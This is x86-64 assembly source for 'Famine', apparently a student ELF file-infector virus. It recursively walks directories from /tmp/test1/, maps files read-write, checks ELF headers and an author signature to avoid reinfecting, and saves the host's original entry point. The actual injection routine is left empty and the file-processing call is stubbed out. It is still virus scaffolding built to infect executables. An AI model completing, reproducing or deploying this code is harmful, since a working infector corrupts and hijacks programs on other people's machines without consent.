bits 64

%include "famine.inc"

global _start

struc dirent64
	.d_ino:      resq 1 ; +0
	.d_off:      resq 1 ; +8
	.d_reclen:   resw 1 ; +16
	.d_type:     resb 1 ; +18
	.d_name:            ; +19
endstruc


section .text

_start:
	sub rsp, 0x8
	push rdx
	push rdi
	push rsi
	push rcx
	push rbx
	mov  rbp, rsp
	sub  rsp, STRUCT_SIZE

	lea rbx, [rel rootdir1]
	.pre_process_dir:
		mov rdi, rbx
		call ft_strlen

		cmp rax, 0
		jle .exit

		cmp rax, 0x1000
		jge .exit

		mov [rbp - CWDPATHSIZE_OFF], rax
	
		mov rdi, rbx
		lea rsi, [rbp - CWDPATH_OFF]
		mov rdx, [rbp - CWDPATHSIZE_OFF]
		call ft_memcpy

		sub rsp, RESV_stack
		call process_root
		add rsp, RESV_stack
		
	
	.exit:
    	cmp qword [rel original_entry], 0
		je .exit_bare
		jmp .exit_within

	.exit_within:
    	mov rax, [rel original_entry]
		add  rsp, STRUCT_SIZE
		mov qword [rsp + 40], rax 

		pop rbx
		pop rcx
		pop rsi
		pop rdi
		pop rdx
		ret

	.exit_bare:
		mov rax, SYS_exit 
		mov rdi, 0
		syscall

process_file:
    push rbx
    push r12
    push r13
    push r14
    push r15
    sub  rsp, 0x100              ; struct stat

    mov  rax, SYS_open
    lea  rdi, [rbp - FILEPATH_OFF]
    mov  rsi, O_RDWR
    mov  rdx, 0
    syscall

    test rax, rax
    js   .eof                    ; open failed
    mov  r12, rax                ; copy fd

    mov  rax, SYS_fstat
    mov  rdi, r12
    mov  rsi, rsp
    syscall

    test rax, rax
    js   .close_fd

    mov  r13, [rsp + 48]         ; st_size (offset 48)
    cmp  r13, 64                 ; must at least fit one ELF64 header
    jl   .close_fd

    mov  rax, SYS_mmap
    xor  rdi, rdi                ; addr = NULL
    mov  rsi, r13                ; file size
    mov  rdx, PROT_RW            ; PROT_READ|PROT_WRITE
    mov  r10, MAP_SHARED
    mov  r8,  r12                ; fd
    xor  r9,  r9                 ; offset = 0
    syscall
    cmp  rax, -4096              ; mmap returns -errno as huge unsigned
    ja   .close_fd
    mov  rbx, rax                ; rbx = mmap base

    mov  eax, 0x464c457f         ; "\x7FELF" magic bytes
    cmp  dword [rbx], eax
    jne  .munmap_close

    cmp  byte [rbx + 4], 2       ; check if 64bit
    jne  .munmap_close

    cmp  byte [rbx + 5], 1       ; check if little indian
    jne  .munmap_close

    cmp  byte [rbx + 6], 1       ; EI_VERSION = EV_CURRENT
    jne  .munmap_close

    movzx eax, word [rbx + 18]
    cmp  eax, 62				 	; check if x86 arch
    jne  .munmap_close

    movzx eax, word [rbx + 16]
    cmp  eax, 2						; ET_EXEC
    je   .check_phdrs
    cmp  eax, 3						; ET_DYN
    jne  .munmap_close

	.check_phdrs:
		cmp  qword [rbx + 32], 0     ; e_phoff
		je   .munmap_close
		cmp  word  [rbx + 56], 0     ; e_phnum
		je   .munmap_close
		jmp  .check_infected

	.check_infected:
		cmp  r13, sig_len            ; must be ≥ sig_len
		jl   .inject_file

		lea  rdi, [rbx + r13]        ; end of file
		sub  rdi, sig_len            ; end of file - sig_len
		lea  rsi, [rel signature]    ; signature string
		mov  rcx, sig_len            ; sig_len
		.cmp_sig_loop:
			mov  al, [rdi]
			cmp  al, [rsi]
			jne  .inject_file
			inc  rdi
			inc  rsi
			dec  rcx
			jnz  .cmp_sig_loop
			jmp  .munmap_close        ; already infected skip

	.inject_file:


	.munmap_close:
		mov  rax, SYS_munmap
		mov  rdi, rbx
		mov  rsi, r13                ;file size
		syscall

	.close_fd:
		mov  rax, SYS_close
		mov  rdi, r12
		syscall

	.eof:
		add  rsp, 0x100
		pop  r15
		pop  r14
		pop  r13
		pop  r12
		pop  rbx
		ret


process_root:
	;; r12: cwd fd
	mov rax, SYS_write
	mov rdi, 1
	lea rsi, [rbp - CWDPATH_OFF]
	mov rdx, [rbp - CWDPATHSIZE_OFF]
	syscall
	call .print_n

	mov rax, SYS_open
	lea rdi, [rbp - CWDPATH_OFF]
	mov rsi, O_DIRECTORY 
	mov rdx, 0
	syscall
	cmp rax, 0
	jl .custom_ret

	mov r12, rax
	push qword r12

	.ents_read:
		;; r13: ents length
		pop qword r12
		mov rax, SYS_getdents64
		mov rdi, r12
		mov rsi, rsp
		add rsi, 0x8 ; ret

		mov rdx, RESV_stack
		syscall
		cmp rax, 0
		jle .custom_ret
		
		mov r13, rax
		mov rcx, 0
		push qword r12
		.process_ents:
			;; r14: current ents
			;; rcx: counter
			mov r14, rsp
			add r14, 0x10 ; r12+ret
			;;
			add r14, rcx
			push qword r13
			push qword rcx

			;; eliminate "."
			lea rsi, [r14+dirent64.d_name]
			lea rdi, [rel cdir]
			mov rdx, 1
			call ft_strcmp
			cmp rax, 0
			je .process_ents_end

			;; eliminate ".."
			lea rsi, [r14+dirent64.d_name]
			lea rdi, [rel pdir]
			mov rdx, 2
			call ft_strcmp
			cmp rax, 0
			je .process_ents_end
			
			cmp byte [r14+dirent64.d_type], DT_REG
			je .pre_process_file

			cmp byte [r14+dirent64.d_type], DT_DIR
			je .branch_it

			.process_ents_end:
				pop qword rcx
				pop qword r13
				movzx rax, word [r14+dirent64.d_reclen]
				add rcx, rax
				cmp rcx, r13
				jl .process_ents
	
		jmp .ents_read
			

	.custom_ret:
		pop qword rdx
		jmp rdx
	
	.branch_it:
		;;;
		lea rsi, [rbp - CWDPATH_OFF]
		add rsi, [rbp - CWDPATHSIZE_OFF]
		lea rdi, [r14+dirent64.d_name]
		call ft_strlen
		mov rdx, rax
		add [rbp - CWDPATHSIZE_OFF], rdx
		call ft_memcpy
		lea rax, [rbp - CWDPATH_OFF]
		add rax, [rbp - CWDPATHSIZE_OFF]
		mov [rax], byte 0x2f; /
		add [rbp - CWDPATHSIZE_OFF], byte 0x1

		push qword r14

		sub rsp, RESV_stack
		call process_root
		add rsp, RESV_stack

		pop qword r14

		lea rdi, [r14+dirent64.d_name]
		call ft_strlen
		add rax, 0x1
		lea rsi, [rbp - CWDPATH_OFF]
		add rsi, [rbp - CWDPATHSIZE_OFF]
		sub rsi, rax
		mov rdx, rax
		sub [rbp - CWDPATHSIZE_OFF], rax
		call ft_memset

		jmp .process_ents_end

	.pre_process_file:
		lea rsi, [rbp - FILEPATH_OFF]
		lea rdi, [rbp - CWDPATH_OFF]
		mov rdx, [rbp - CWDPATHSIZE_OFF]
		mov [rbp - FILEPATHSIZE_OFF], rdx
		call ft_memcpy
		lea rdi, [r14+dirent64.d_name]
		call ft_strlen
		add [rbp - FILEPATHSIZE_OFF], rax
		lea rsi, [rbp - FILEPATH_OFF]
		add rsi, [rbp - CWDPATHSIZE_OFF]
		lea rdi, [r14+dirent64.d_name]
		mov rdx, rax
		call ft_memcpy

		mov rax, SYS_write
		mov rdi, 1
		lea rsi, [rbp - FILEPATH_OFF]
		mov rdx, [rbp - FILEPATHSIZE_OFF]
		syscall
		call .print_n
		
		;; CALL PROCESS FILES

		lea rsi, [rbp - FILEPATH_OFF]
		mov rdx, [rbp - FILEPATHSIZE_OFF]
		mov qword [rbp - FILEPATHSIZE_OFF], qword 0x0
		call ft_memset
		jmp .process_ents_end

	.print_n:
		mov rax, SYS_write
		mov rdi, 1
		lea rsi, [rel nl]
		mov rdx, 1
		syscall
		ret

cdir:            db ".", 0x0
pdir:            db "..", 0x0
nl:              db 0xa
signature:       db "Famine version 1.0 (c)oded by Yuuta & beddinoa", 0
sig_len:         equ $ - signature - 1
rootdir1:        db "/tmp/test1/", 0x0
rootdir2:        db "/tmp/test2/", 0x0
parasite_vaddr:  dq 0
original_entry:  dq 0
_end: